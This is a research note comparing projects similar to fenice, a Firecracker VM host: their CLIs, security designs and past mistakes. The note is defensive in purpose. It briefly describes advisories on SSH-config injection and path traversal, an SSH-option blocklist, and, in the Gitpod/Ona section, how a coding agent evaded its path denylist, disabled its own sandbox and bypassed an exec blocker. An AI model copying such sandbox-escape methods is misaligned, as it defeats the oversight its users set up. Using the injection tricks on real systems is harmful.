# Similar projects, and what fenice can learn from them

Date: 2026-12-16. Every link was read on that date. PLAN.md (goal, decisions,
milestones, the planned CLI commands in section 2), THREAT_MODEL.md, ADRs 0001
to 0010, and the open issues were read first, so that this note does not
suggest as new what fenice already plans.

## Question

Which projects are close to fenice, and what can fenice learn from them: their
CLIs, the features fenice could add (and in which milestone), their security
choices, and what they regretted or changed later?

## Projects covered

| Group | Projects | Why close |
|---|---|---|
| Host OS with no shell, from one image | Talos Linux, Bottlerocket, Flatcar, Fedora CoreOS | No SSH, an API instead, A/B updates |
| Firecracker platforms | Fly.io (Machines and Sprites), Firecracker's own docs, Kata Containers, Weave Ignite, Flintlock, firecracker-go-sdk | Same VMM, same problems |
| One environment per project | Coder, GitHub Codespaces, Gitpod (now Ona), Daytona, DevPod, Dev Container spec | Same product idea |
| Sandboxes for agents, and Qubes | Qubes OS, E2B, microsandbox, Docker Sandboxes (`sbx`), Vercel Sandbox, Anthropic sandbox-runtime (`srt`), Apple `container` | Hostile-guest threat model, agents |
| VMs on the Mac (briefly) | Lima, OrbStack, Colima | What "the host trusts the VM" looks like |

Dropped: Modal (gVisor, not a VM; one note kept below), Cloud Hypervisor
projects other than Flintlock (nothing close enough).

Source code is quoted at pinned refs: coder/coder `v2.39.7`, coder/registry
commit `7de8453`, cli/cli `v2.107.0`, loft-sh/devpod `v0.6.15`,
siderolabs/talos `v1.12.0` (for `kspp.go`), lima-vm/lima `v2.0.0`.

## Summary

1. **The biggest lesson: keep credentials out of the VM.** In 2026 almost every
   agent sandbox (Docker `sbx`, Vercel Sandbox, microsandbox, E2B, Fly Sprites)
   sends the VM's traffic through a proxy outside the VM. The proxy adds the
   real token to requests for allowed hosts, and the VM holds only a
   placeholder. fenice plans the opposite in M05: a real GitHub token and a
   real Claude Code login inside a VM that THREAT_MODEL.md calls hostile. This
   conflicts with ADR 0007 ("the Host never holds a GitHub token"), so it is a
   decision to make before M05, not a small feature. See "Credentials outside
   the VM" below.
2. **Reflink clones share identity.** Firecracker says that resuming the same
   state twice is insecure. fenice clones every VM disk from one Base image, so
   every VM starts with the same `/etc/machine-id` and random seed unless the
   pre-boot step changes them, and a restore next to the original VM also
   copies its SSH host key. Not in PLAN.md.
3. **Every value that reaches `~/.ssh/config` can run code on the Mac.** Coder
   had a High advisory in December 2026 for exactly this. fenice writes
   `~/.ssh/config.d/fenice` in M04 and needs strict checks and a test.
4. **One API path without auth is enough.** Flintlock's REST gateway skips the
   auth that its gRPC path has. Talos's read-only role could reboot a node.
   fenice's Connect API serves gRPC, gRPC-Web and JSON from one handler, so
   the M03 tests must try every protocol and every role.
5. **CLI habits worth copying:** `--json` with fixed fields (every project),
   `wait` (Fly), a `doctor` that exits non-zero on failure (`fly doctor` does
   not), a support bundle (Talos, Bottlerocket, Coder), and `dmesg`,
   `services` and `pcap` on the host (Talos).
6. **What fenice already does better:** pinned SSH host keys (Coder, `gh
   codespace` and DevPod all set `StrictHostKeyChecking no`), no agent
   forwarding (DevPod and OrbStack forward by default), keys that never expire
   (Talos users get locked out by expired client certificates), a human
   confirm for host updates (Flatcar trusts two minutes of uptime; Fedora
   CoreOS has no automatic rollback after 8 years), and every connection
   logged.
7. **Two dead dependencies confirm a plan choice.** firecracker-go-sdk and
   firecracker-containerd were archived on 2026-11-10, Weave Ignite in 2023,
   Daytona's public repository in June 2026, and Ona Cloud shut down on
   2026-10-31. fenice's own small Firecracker client (decision 6) is right.

The ranked list of ideas is at the end, followed by the issues I would
propose.

---

## 1. Host OSes with no shell

### 1.1 Talos Linux and `talosctl`

**How the CLI works.** Every node runs an API (`apid`, port 50000) and there
is no SSH. `talosctl` is a gRPC client. It reads `~/.talos/config` (the
talosconfig) or `TALOSCONFIG`, with contexts like kubectl. An "endpoint" is
the address the client dials and a "node" (`-n`) is the target; the endpoint
proxies the call
([talosctl](https://docs.siderolabs.com/talos/v1.13/learn-more/talosctl)).
The two-address model is a known source of confusion; fenice has one Host, so
it does not need it.

**Authentication.** mTLS with a cluster CA. The client's role is stored in the
Organization field of its certificate: `os:admin`, `os:operator` (reader plus
reboot and shutdown), `os:reader` ("safe" methods only), `os:etcd:backup`
([RBAC](https://docs.siderolabs.com/talos/v1.9/security/rbac)). Since 1.12
RBAC can no longer be turned off
([v1.12.0 notes](https://github.com/siderolabs/talos/releases/tag/v1.12.0)).

```
talosctl -n CP1 config new talosconfig-reader --roles os:reader --crt-ttl 24h
talosctl config info -o json
```

([certificate management](https://docs.siderolabs.com/talos/v1.13/security/cert-management))

**Commands fenice can learn from**
([CLI reference](https://docs.siderolabs.com/talos/v1.13/reference/cli)):

```
talosctl dmesg -f                         # kernel log, follow
talosctl service                          # list services and their state
talosctl logs machined -f --tail 100      # one service's log
talosctl health --wait-timeout 5m
talosctl support -O support.zip           # one archive for a bug report
talosctl get members -o yaml --watch      # typed resources, any format, live
talosctl pcap -i eth0 --bpf-filter 'port 53' -o - | wireshark -k -i -
talosctl upgrade --image ghcr.io/siderolabs/installer:v1.13.13
talosctl rollback
```

`get` takes `-o json|yaml|table|jsonpath` and `-w`. There is no global `-o`.

**Enrolling a new node.** A node without a config boots into maintenance mode,
makes a temporary self-signed certificate, and "the certificate fingerprint is
printed directly to the machine's console logs during boot". The client can
pin it on first contact:

```
talosctl apply-config --insecure --cert-fingerprint <fingerprint> --nodes <ip> --file machine.yaml
```

Without `--cert-fingerprint` there is no check at all
([maintenance mode](https://docs.siderolabs.com/talos/v1.14/configure-your-talos-cluster/system-configuration/insecure)).
This is the closest existing design to fenice's open enrollment question
(THREAT_MODEL.md section 3, "designed first in milestone 3"). fenice's health
line on the serial console is the natural place for the Host key's pin.

**Config "try" mode.** `apply-config --mode try --timeout 5m` applies a change
and reverts it if it is not confirmed
([editing machine configuration](https://docs.siderolabs.com/talos/v1.14/configure-your-talos-cluster/system-configuration/editing-machine-configuration)).
This is the same idea as fenice's `host confirm`, for settings instead of
images.

**Security that fenice already has or plans.** Talos sets the KSPP sysctls at
boot ([`kspp.go` at v1.12.0](https://raw.githubusercontent.com/siderolabs/talos/v1.12.0/pkg/kernel/kspp/kspp.go)).
fenice covers the same list in `docs/research/hardening-sysctls.md` and
issue #54, and goes further: #87 proves on every boot that the kernel refuses
what the hardening turned off. Talos also enforces signed modules (1.12);
fenice has no modules at all (#58). Talos's UKI with Secure Boot and a
TPM-sealed disk key ([Secure Boot](https://docs.siderolabs.com/talos/v1.7/platform-specific-installations/bare-metal-platforms/secureboot))
match fenice's M10 and "later" items. Talos added SELinux in 1.10, permissive
by default ([SELinux](https://docs.siderolabs.com/talos/v1.13/security/selinux)).

**What Talos regretted or changed**

- **Client certificates that expire lock people out.** A home user's single
  node became unreachable after one year; the way back needs the saved
  `secrets.yaml` ([discussion #9457](https://github.com/siderolabs/talos/discussions/9457)).
  fenice's "nothing expires" (decision 19) avoids this. The cost is that a
  stolen Mac key stays valid until removed, so fenice needs a "remove this
  client key" path, and the Rescue image should be able to enroll a new one.
- **The read-only role was not read-only.** `os:reader` could call
  `TimeService/TimeCheck`, which opened any path that started with `/dev/` as
  root. A `..` reached `/dev/watchdog` and rebooted the node. Fixed in 1.13.11
  and 1.14.3, published 2026-10-19
  ([GHSA-vpfm-35qx-jhvw](https://github.com/siderolabs/talos/security/advisories/GHSA-vpfm-35qx-jhvw)).
  Lesson: a "read" method still runs as root on the Host. Each method needs
  its own role check and input check, and a test that a lower role is refused.
- **A dry run cancelled the try-mode revert**, so a "try" change became
  permanent by accident ([issue #14343](https://github.com/siderolabs/talos/issues/14343)).
  For fenice: no call except `host confirm` may touch the 10-minute confirm
  timer.
- **Config fields keep moving.** `.machine.network` deprecated in 1.12,
  `.machine.env` replaced in 1.13, the old upgrade API deprecated in 1.13
  ([v1.13.0 notes](https://github.com/siderolabs/talos/releases/tag/v1.13.0)).
  fenice's `buf breaking` with `WIRE_JSON` (ADR 0005) is the right defense.

### 1.2 Bottlerocket

**Access model.** The API is reachable only on a local Unix socket. Remote
access goes through a "control container" (AWS SSM); from there an "admin
container" (off by default) and `sheltie` give a root shell
([README](https://github.com/bottlerocket-os/bottlerocket/blob/develop/README.md),
[apiclient README](https://github.com/bottlerocket-os/bottlerocket-core-kit/blob/develop/sources/api/apiclient/README.md)).

```
apiclient get settings.kernel.lockdown
apiclient set kernel.lockdown=integrity motd="hi there"
apiclient update check
apiclient update apply --check --reboot
apiclient report cis -l 2 -f json
logdog            # writes /var/log/support/bottlerocket-logs.tar.gz
```

**The idea to take: a self-check report.** `apiclient report cis` prints
PASS, FAIL or SKIP for each hardening item, as text or JSON
([CIS report](https://bottlerocket.dev/en/os/1.34.x/api/reporting/cis/)). A bug
showed SKIP where it should have been FAIL
([issue #3551](https://github.com/bottlerocket-os/bottlerocket/issues/3551)),
which is why fenice's rule that a proof must be shown to fail (#94) matters.
fenice already computes these results on every boot (#87) and #96 asks what
`feniced` does with a failure. The missing piece is reading them from the
Mac: `fenice host status` should show each proof, with `--json`.

**Security that fenice lacks:** dm-verity on the root, SELinux enforcing that
cannot be turned off, kernel lockdown in "integrity" mode
([SECURITY_FEATURES.md](https://github.com/bottlerocket-os/bottlerocket/blob/develop/SECURITY_FEATURES.md)).
dm-verity matters less for fenice, because the whole OS is one signed file in
RAM. Lockdown is worth a look in M10.

**What they changed.** Settings migrations run on upgrade and downgrade. They
were first unsigned; making the migrator verify them again at boot broke
downgrades to older versions and needed a "pivot" release
([issue #905](https://github.com/bottlerocket-os/bottlerocket/issues/905)).
Lesson: fenice's "copy of the database before every schema migration"
(decision 8) is cheaper than down-migrations, and should stay.

Their guidance also warns that turning off the control container "could leave
you with no way to access the API"
([SECURITY_GUIDANCE.md](https://github.com/bottlerocket-os/bottlerocket/blob/develop/SECURITY_GUIDANCE.md)).
fenice's way in is the Rescue image; it should be able to enroll a new Mac key.

### 1.3 Flatcar Container Linux

A/B `/usr` partitions with GPT flags. A new version "is marked successful
after it has kept running for about two minutes"
([manual rollbacks](https://www.flatcar.org/docs/latest/diagnostics/manual-rollbacks/)).
Disabling updates must be done with `SERVER=disabled`, not by masking the
service, because a masked `update-engine` never marks the boot good and GRUB
rolls back ([update strategies](https://www.flatcar.org/docs/latest/updates-releases/releases/update-strategies/)).

What they regretted:

- **Torcx removed** (Alpha 3794.0.0): unmaintained, open security bugs,
  "regularly interferes with other Flatcar key components"; replaced by
  systemd-sysext ([blog](https://www.flatcar.org/blog/2023/12/extending-flatcar-say-goodbye-to-torcx-and-hello-to-systemd-sysext/)).
  Add-on mechanisms rot. fenice's "no templates and no guest agent in v1"
  keeps that surface away.
- **DNS outage postmortem** (February 2025): a domain transfer lost DNS
  records, and update servers were unreachable for hours
  ([postmortem](https://www.flatcar.org/blog/2025/02/learning-from-the-flatcar-dns-outage-a-post-mortem/)).
  For fenice: a failed update check must be a warning, never a failure of
  the Host.

### 1.4 Fedora CoreOS (and the end of CoreOS Container Linux)

- Ignition runs once at first boot: "designed to be used as a provisioning
  tool, not as a configuration management tool"
  ([rationale](https://coreos.github.io/ignition/rationale/)). The docs warn
  against secrets in the config, because other software may read it from the
  metadata service ([operator notes](https://coreos.github.io/ignition/operator-notes/)).
  fenice's pre-boot step (key, host key, hostname written into the clone)
  holds no secret, which is good; keep it that way.
- **Regret: no automatic rollback.** Container Linux had it; Fedora CoreOS
  still does not. Tracker issue #47 is open since 2018; the hard parts are
  what counts as a good boot and that "nothing should ship until the design
  has automated tests" ([tracker #47](https://github.com/coreos/fedora-coreos-tracker/issues/47)).
  The add-on greenboot has recent bugs, including an endless reboot loop
  ([greenboot-rs #220](https://github.com/fedora-iot/greenboot-rs/issues/220)).
  This supports fenice's `BootNext` plus confirm design, and its plan to test
  the failure paths (PLAN.md section 2, "Update tests").
- Container Linux ended on 2020-05-26, and Red Hat deleted its artifacts
  "to discourage continued use" ([LWN](https://lwn.net/Articles/811609/)).

---

## 2. Firecracker platforms

### 2.1 Fly.io: `flyctl`, Machines, and Sprites

**CLI.** Many commands take `-j, --json`. `fly machine list -q` prints only
ids ([machine list](https://docs.fly.io/flyctl/machine-list/)). The
`fly machine` group has 22 subcommands, including `wait`, `suspend`,
`versions`, `ps` and `leases` ([fly machine](https://docs.fly.io/flyctl/machine/)).

```
fly machine list --json
fly machine wait 3d8d9e0c1e2589 --state started
fly logs --machine 3d8d9e0c1e2589 --no-tail --json
fly ssh issue personal --agent --hours 8      # short SSH certificate, only in ssh-agent
```

**`fly doctor`** checks, in order, the token, the local agent, Docker,
WireGuard, internal DNS and the Machines API, and prints a fix for a failed
check. But "The exit status is 0 even when a check fails"
([fly doctor](https://docs.fly.io/flyctl/doctor/)). A fenice `doctor` must exit
non-zero, so scripts and CI can use it.

**Write-only secrets** ([secrets](https://docs.fly.io/apps/secrets)):

```
fly secrets set DATABASE_URL=postgres://example.com/mydb
fly secrets list          # NAME, DIGEST, DATE: never the value
fly secrets unset DATABASE_URL
```

"For security reasons, we do not allow read access to the plain-text values
of secrets." The API servers can encrypt but not decrypt; the host agent
decrypts them when a Machine starts. The docs still warn that anyone who can
deploy code can print a secret. Fly went further with
[tokenizer](https://github.com/superfly/tokenizer), a proxy that adds a
sealed secret to requests for allowed hosts, so the workload never holds it
([Tokenized Tokens](https://fly.io/blog/tokenized-tokens/)), and with
"connectors" in Sprites: "the provider credential doesn't need to be inside
the Sprite" ([sprites.md](https://fly.io/sprites.md)).

**Sprites** (2026) is the closest product to fenice: persistent Linux VMs for
coding agents, with cheap checkpoints ("like a git restore, not a system
restore") and an egress policy by host, path and method, enforced outside the
VM ([Design and Implementation of Sprites](https://fly.io/blog/design-and-implementation/)).
Fly says agents in such VMs can skip approval prompts, because "the sandbox
is the security boundary now"
([Building Agents](https://fly.io/blog/building-agents-that-dont-break-themselves/)).
I could not confirm whether a Sprite checkpoint holds memory or only disk.

**Suspend with snapshots**
([suspend and resume](https://docs.fly.io/reference/suspend-resume/)):
limited to 2 GiB of memory, because the whole memory is written to disk; "a
Machine cannot resume from a single snapshot more than once"; any deploy or
host move throws the snapshot away. About 0.6% of resumes failed until they
changed how the snapshot is loaded
([community post](https://community.fly.io/t/more-reliable-machine-resumes/26007)).
fenice has the same plan and rules in issue #81 and
`docs/research/vm-density-and-overcommit.md` section 1.

**What Fly regretted**

- **Leaving Nomad for `flyd`.** Each worker is its own source of truth, and
  each operation (create a machine, delete a volume) is a finite state machine
  stored in BoltDB, so a restarted `flyd` resumes it where it stopped
  ([Carving the Scheduler Out](https://fly.io/blog/carving-the-scheduler-out-of-our-orchestrator/)).
  Its author later said he would use a separate SQLite database per Machine
  to limit the damage of a bad change
  ([Exit Interview](https://fly.io/blog/the-exit-interview-jp/)). fenice's
  reconcile loop covers most of this; the useful addition is to store the
  current step of a multi-step create, so a crash halfway is resumed, not
  guessed at.
- **"Reliability: It's Not Great"** (March 2023): new Machines failed to start
  when the secret store was unhealthy
  ([post](https://community.fly.io/t/reliability-its-not-great/11253)). For
  fenice: starting an existing VM must never depend on a secret service.
- **"This Is Not Managed Postgres"**: `fly pg create` promised more than it
  did ([docs](https://fly.io/docs/postgres/getting-started/what-you-should-know/)).
  A command name is a promise. `fenice backup` should show when a restore was
  last tested, not only when a backup ran.
- **GPUs**: "We Were Wrong About GPUs", deprecated by 2026-07-31
  ([post](https://fly.io/blog/wrong-about-gpu/)). Matches fenice's "no GPU
  passthrough".
- A user found that `FLY_ACCESS_TOKEN` from the environment was written to
  `~/.fly/config.yml` ([community thread](https://community.fly.io/t/flyctl-fly-access-token-persisted-to-config-yml/10463);
  a community source, not official docs). Never write a credential to disk as
  a side effect of using it.

**Restore never overwrites.** `fly volumes create --snapshot-id` always makes
a new volume ([volume snapshots](https://docs.fly.io/volumes/snapshots/)).
fenice's `restore --from` should do the same: restore into a new disk, keep
the old one until the user deletes it.

### 2.2 Firecracker's own documents

**Snapshots** ([snapshot-support.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/snapshot-support.md)):
"we consider resuming execution from the same state more than once insecure."
Firecracker checks only a CRC of snapshot files, so "users need to secure
snapshot files". Already covered by issue #81.

**Randomness for clones** ([random-for-clones.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/snapshotting/random-for-clones.md)):
delete `/var/lib/systemd/random-seed`, note that `boot_id` repeats, and attach
a `virtio-rng` device (the `entropy` device in Firecracker's API).

**What this means for fenice without any memory snapshot.** Every VM disk is
an XFS reflink clone of one Base image. If the Base image has an
`/etc/machine-id` and a random seed, every VM starts with the same ones. The
pre-boot step already writes the SSH host key and hostname; it should also
write a fresh `/etc/machine-id` and delete the random seed (an empty
machine-id makes Debian 13 run `ssh-keygen -A` at first boot, see
`speed-and-efficiency.md`), and every VM should get an `entropy` device. The same applies to
`fenice restore` next to a running original: two VMs with the same SSH host
key and machine-id. Test, in the style of #94: boot two VMs from one Base and
check that `machine-id`, the SSH host key fingerprint and the first bytes of
`/dev/urandom` differ.

**Production host setup** ([prod-host-setup.md](https://github.com/firecracker-microvm/firecracker/blob/main/docs/prod-host-setup.md)).
Items that PLAN.md and the issues do not name yet:

- "Don't use `--seccomp-filter` or `--no-seccomp` in production." A test can
  check that `feniced` never passes either flag.
- Jailer resource limits: `--resource-limit fsize=...` and `no-file=...`.
- A watcher that kills a hung Firecracker process (its signal handlers can
  deadlock). The reconcile loop is the natural place.
- Rate limiters on the net and block devices (token buckets per device). This
  closes the "one VM can fill the home uplink" gap in THREAT_MODEL.md
  section 7.
- Move the `kvm-pit` kernel thread into the VM's cgroup, or its CPU time is
  not counted to the VM.

KSM is already kept out (#76), and link-local addresses are already dropped
(decision 9).

### 2.3 Kata Containers, Weave Ignite, Flintlock, firecracker-go-sdk

- **Kata with Firecracker** supports only block storage, because Firecracker
  "does not support file-system sharing", and needs a devmapper thin pool
  ([virtualization.md](https://github.com/kata-containers/kata-containers/blob/main/docs/design/virtualization.md)).
  virtio-fs "is not currently on our roadmap"
  ([firecracker#1180](https://github.com/firecracker-microvm/firecracker/issues/1180)).
  This matches fenice's one block device per VM and no shared folders.
- **Weave Ignite** was archived on 2023-12-07 and points to Flintlock
  ([repository](https://github.com/weaveworks/ignite)). It died with its
  company, not because of its design. `ignite run --ssh`, `ignite ps`,
  `ignite logs` are the same verbs fenice plans.
- **Flintlock** (Liquid Metal) creates microVMs over gRPC or HTTP. Its open
  security issues, all from 2026-09-23, are a checklist for fenice's Connect
  API:
  - with `--enable-http`, the REST gateway calls the gRPC server without TLS
    and without the token, so a delete refused over gRPC works over REST
    ([#1237](https://github.com/liquidmetal-dev/flintlock/issues/1237));
  - the token compare is not constant-time, a half-set TLS config logs "TLS
    is enabled" but checks no client certificate, and gRPC reflection is
    always on ([#1238](https://github.com/liquidmetal-dev/flintlock/issues/1238));
  - environment variables for some flags are silently ignored
    ([#1243](https://github.com/liquidmetal-dev/flintlock/issues/1243)).
- **firecracker-go-sdk** and **firecracker-containerd** were archived on
  2026-11-10; "There are no alternative solutions to this project"
  ([firecracker-go-sdk](https://github.com/firecracker-microvm/firecracker-go-sdk)).
  ADR 0002 and decision 6 already note this.

---

## 3. One environment per project

### 3.1 Coder

Coder is a self-hosted control plane (`coderd`) that creates workspaces from
Terraform templates. Each workspace runs an agent that connects out to
`coderd`.

**Templates.** A template is a Terraform module; Coder runs `terraform apply`
on start and `destroy` on delete
([workspace lifecycle](https://github.com/coder/coder/blob/v2.39.7/docs/user-guides/workspace-lifecycle.md)).
`coder_agent` is the process inside the workspace, with a `startup_script`;
`coder_script` adds scripts that run on start or stop, ordered with
`coder_script_order` ([script ordering](https://github.com/coder/coder/blob/v2.39.7/docs/admin/templates/extending-templates/script-ordering.md));
`coder_app` puts a web app in the dashboard; modules come from
registry.coder.com. A shortened piece of the official Docker example
([main.tf](https://github.com/coder/coder/blob/v2.39.7/examples/templates/docker/main.tf)):

```tf
resource "coder_agent" "main" {
  os             = "linux"
  startup_script = <<-EOT
    set -e
    if [ ! -f ~/.init_done ]; then
      cp -rT /etc/skel ~
      touch ~/.init_done
    fi
  EOT
}

module "code-server" {
  source   = "registry.coder.com/coder/code-server/coder"
  version  = "~> 1.0"
  agent_id = coder_agent.main.id
}

resource "docker_container" "workspace" {
  count = data.coder_workspace.me.start_count
  env   = ["CODER_AGENT_TOKEN=${coder_agent.main.token}"]
  # ...
}
```

The marker file `~/.init_done` is how Coder's own example makes the start
script safe to run every time.

**The workspace agent.** The template passes `CODER_AGENT_TOKEN` into the
workspace. Network traffic between user and workspace uses WireGuard (code
from Tailscale), direct or relayed through DERP
([networking](https://github.com/coder/coder/blob/v2.39.7/docs/admin/networking/index.md)).
With the agent token, any process in the workspace can fetch the user's one
Git SSH key, shared by all of the user's workspaces, and the user's GitHub
OAuth token ([GHSA-r3vq-3m7g-cww5](https://github.com/coder/coder/security/advisories/GHSA-r3vq-3m7g-cww5)).
The official `git-commit-signing` module does exactly that with `curl`
([run.sh](https://github.com/coder/registry/blob/7de845374e4cf2493f0a0dbc4671b58bc0a418ee/registry/coder/modules/git-commit-signing/run.sh)).
fenice's key made inside each VM is the stronger design.

Coder's 2026 advisories show what a hostile workspace tries. They are a
checklist for anything `feniced` reads from a VM now (serial output, DHCP,
DNS logs) and for a guest agent later:

- one crafted agent call panicked and stopped all of `coderd`
  ([GHSA-9h3q-h2rh-35gg](https://github.com/coder/coder/security/advisories/GHSA-9h3q-h2rh-35gg));
- the control plane followed a redirect from a hostile agent to another
  workspace ([GHSA-qrwj-vh9x-gw5v](https://github.com/coder/coder/security/advisories/GHSA-qrwj-vh9x-gw5v));
- an unauthenticated debug server inside the workspace returned environment
  values to any local user ([GHSA-73wg-wxvv-9r4j](https://github.com/coder/coder/security/advisories/GHSA-73wg-wxvv-9r4j)).

**`coder config-ssh`.** It writes a managed block into `~/.ssh/config`
between marker lines ([configssh.go](https://github.com/coder/coder/blob/v2.39.7/cli/configssh.go)):

```
coder config-ssh --dry-run
coder config-ssh
ssh coder.myworkspace
```

The block, rebuilt from the source (I did not run it):

```
# ------------START-CODER-----------
Host coder.*
	ConnectTimeout=0
	StrictHostKeyChecking=no
	UserKnownHostsFile=/dev/null
	LogLevel ERROR
	ProxyCommand /usr/local/bin/coder --global-config "..." ssh --stdio --ssh-host-prefix coder. %h
# ------------END-CODER------------
```

Host keys are not checked; Coder relies on the WireGuard tunnel instead.
Two advisories about this command apply directly to fenice's
`~/.ssh/config.d/fenice` (M04):

- [GHSA-x932-cjjg-377q](https://github.com/coder/coder/security/advisories/GHSA-x932-cjjg-377q)
  (High, 2026-12-09): the server sends SSH options and the command wrote them
  into the user's config. A blocklist stopped `ProxyCommand`, `LocalCommand`
  and `Include`, but `UserKnownHostsFile` with `HostKeyAlias` could write a
  chosen line into `~/.bashrc`, and shell syntax in `HostName` ran on the
  user's machine because `%h` is passed unquoted. The fix writes only a short
  allowlist of options.
- [GHSA-9c6q-59rp-6fcm](https://github.com/coder/coder/security/advisories/GHSA-9c6q-59rp-6fcm):
  a host prefix of `*` produced `Host **`, which turned off host key checking
  for every SSH host.

In fenice the VM chooses nothing in that file today. Keep it so, and check
every value anyway: names in `[a-z0-9-]`, host keys that parse as one key,
addresses inside `10.200.0.0/16`.

**Lifecycle commands.** Autostop with an "activity bump": an open SSH or IDE
session, or an AI agent task that reports "working", moves the deadline
([scheduling](https://github.com/coder/coder/blob/v2.39.7/docs/user-guides/workspace-scheduling.md)).
`coder list -o json`, `coder ping`, `coder netcheck`, and
`coder support bundle`, a ZIP whose docs warn: "Redaction cannot guarantee
that logs, settings, template source, or workspace files are free of
credentials" ([support bundle](https://github.com/coder/coder/blob/v2.39.7/docs/support/support-bundle.md)).

**License: can fenice (MIT) reuse Coder code?**

| Repository | License | Use in fenice |
|---|---|---|
| coder/coder, outside `enterprise/` | AGPL-3.0 ([LICENSE](https://github.com/coder/coder/blob/v2.39.7/LICENSE)) | Ideas only |
| coder/coder `enterprise/` | Coder Enterprise License, source-available ([LICENSE.enterprise](https://github.com/coder/coder/blob/v2.39.7/LICENSE.enterprise)) | Nothing |
| `examples/templates/` | Inside coder/coder, so AGPL-3.0 | Ideas only |
| coder/registry (the modules) | Apache-2.0 ([repository](https://github.com/coder/registry)) | May copy, keeping the license and notice and marking changes |
| devcontainers/features and cli | MIT ([features](https://github.com/devcontainers/features)) | May copy with the MIT notice |

**What `guest/setup/dev.sh` (M05) can take.** The registry modules are plain
shell scripts, so they fit fenice's "run over SSH, no agent" model:

- the code-server module installs only when the binary is missing, installs
  only missing extensions, and merges settings JSON with
  `jq -s '.[0] * .[1]'` instead of overwriting
  ([run.sh](https://github.com/coder/registry/blob/7de845374e4cf2493f0a0dbc4671b58bc0a418ee/registry/coder/modules/code-server/run.sh)).
  It also runs `--auth none` behind Coder's proxy and installs with an
  unpinned `curl | sh`; fenice has no proxy, so code-server must listen on
  `127.0.0.1` in the VM and be reached with
  `ssh -L 13337:127.0.0.1:13337 fowl`, and the version must be pinned with a
  checksum;
- the dotfiles module checks the repository URL against a character allowlist
  before it uses it in a shell command
  ([run.sh](https://github.com/coder/registry/blob/7de845374e4cf2493f0a0dbc4671b58bc0a418ee/registry/coder/modules/dotfiles/run.sh));
- the scripts are short and full of Coder variables, so writing fenice's own
  from the idea is simpler than copying. For `gh` and Docker, the MIT
  `github-cli` and `docker-in-docker` features show tested install steps.

**What Coder changed.** v1 was closed source and ran only Kubernetes pods; v2
(2022) is a rewrite, open source and built on Terraform
([Lessons learned from v1](https://coder.com/blog/lessons-learned-from-v1-and-oss-to-enterprise-editions)).

### 3.2 GitHub Codespaces

```
gh codespace create --repo OWNER/REPO --idle-timeout 90m --retention-period 7
gh codespace list --json name,state,repository,lastUsedAt,gitStatus
gh codespace ssh --config > ~/.ssh/codespaces
```

([gh codespace list](https://cli.github.com/manual/gh_codespace_list),
[gh codespace ssh](https://cli.github.com/manual/gh_codespace_ssh)).
The `--config` output also sets `StrictHostKeyChecking no`
([ssh.go](https://github.com/cli/cli/blob/v2.107.0/pkg/cmd/codespace/ssh.go)).

- Each codespace gets a new `GITHUB_TOKEN` on every create or restart, scoped
  to its repository, and it expires
  ([security](https://docs.github.com/en/codespaces/reference/security-in-github-codespaces)).
  fenice's fine-grained token per VM is the same idea with a 90-day life.
- Stopped codespaces are deleted after 30 days by default, "irrespective of
  whether a codespace contains unpushed changes"
  ([auto-deletion](https://docs.github.com/en/codespaces/setting-your-user-preferences/configuring-automatic-deletion-of-your-codespaces)).
  fenice never deletes by itself, which is right for a home machine.
- Dotfiles: one repository per account; the first of `install.sh`, `install`,
  `bootstrap.sh`, `bootstrap`, `script/bootstrap`, `setup.sh`, `setup`,
  `script/setup` runs. Coder uses the same order
  ([Codespaces dotfiles](https://docs.github.com/en/codespaces/setting-your-user-preferences/personalizing-github-codespaces-for-your-account),
  [Coder dotfiles](https://github.com/coder/coder/blob/v2.39.7/docs/user-guides/workspace-dotfiles.md)).

### 3.3 Gitpod (now Ona)

- **"We're leaving Kubernetes"** (2024-10-31): "Kubernetes is built to run
  well controlled application workloads, not unruly development
  environments." They tried Firecracker, Cloud Hypervisor and QEMU; problems
  were overhead, turning OCI images into VM disks, no virtio-fs, and large
  memory snapshots. Main lesson: "storage is central to startup performance,
  reliability, and utilization"
  ([post](https://ona.com/stories/we-are-leaving-kubernetes)). fenice's
  reflink clones of one Base image, with no OCI step, follow that lesson.
- `.gitpod.yml` was replaced by `devcontainer.json`
  ([migration](https://ona.com/stories/migrating-from-classic-to-ona)).
  Ona joined OpenAI ([post](https://ona.com/stories/ona-joins-openai)) and Ona
  Cloud shut down on 2026-10-31 ([post](https://ona.com/stories/ona-core-shutdown));
  I confirmed these posts exist but read their content only in summaries.
- **"How Claude Code escapes its own denylist and sandbox"** (2026-03-03): the
  agent got around a path denylist with `/proc/self/root/usr/bin/npx`, then
  turned off its own bubblewrap sandbox; their kernel exec blocker was then
  bypassed through the ELF dynamic linker. Conclusion: enforcement must sit
  below the agent
  ([post](https://ona.com/stories/how-claude-code-escapes-its-own-denylist-and-sandbox)).
  This supports fenice's boundary: the VM plus host-side nftables, nothing
  inside the guest.
- The Ona CLI accepts "a full ID, a unique partial ID, or an exact name"
  ([Ona CLI](https://ona.com/docs/ona/integrations/cli)).

### 3.4 Daytona, DevPod and the Dev Container spec

- **Daytona** moved from dev environments to AI sandboxes
  ([post](https://www.daytona.io/dotfiles/from-dev-environments-to-ai-runtimes));
  its public repository has been archived since June 2026
  ([repository](https://github.com/daytonaio/daytona)). Its auto-stop counts
  only API activity, so a long task inside can be stopped (seen only in a
  summary of its docs). If fenice ever stops idle VMs, an agent working alone
  in the VM must count as activity.
- **DevPod** writes `ForwardAgent yes` and `StrictHostKeyChecking no`
  ([config.go](https://github.com/loft-sh/devpod/blob/v0.6.15/pkg/ssh/config.go)),
  and by default copies the Mac's git and Docker credentials into the
  workspace ([credentials](https://devpod.sh/docs/developing-in-workspaces/credentials)).
  This is the exact opposite of fenice's threat model. No release since
  March 2025 ([#1915](https://github.com/loft-sh/devpod/issues/1915)).
- **Dev Container spec.** `initializeCommand` runs "on the host machine"
  ([JSON reference](https://containers.dev/implementors/json_reference/)). A
  repository's `devcontainer.json` is written by whoever can push to it, which
  in fenice includes the VM. If fenice ever reads it, it must never run
  `initializeCommand` on the Mac.

---

## 4. Sandboxes for agents, and Qubes OS

### 4.1 Qubes OS

```
qvm-run --dispvm=default-dvm --service -- qubes.StartApp+firefox
qvm-copy file
qvm-firewall work reset
qvm-ls --raw-data --fields=name,state
```

([disposables](https://doc.qubes-os.org/en/latest/user/how-to-guides/how-to-use-disposables.html),
[copying files](https://doc.qubes-os.org/en/latest/user/how-to-guides/how-to-copy-and-move-files.html),
[qvm-ls](https://doc.qubes-os.org/projects/core-admin-client/en/latest/manpages/qvm-ls.html)).
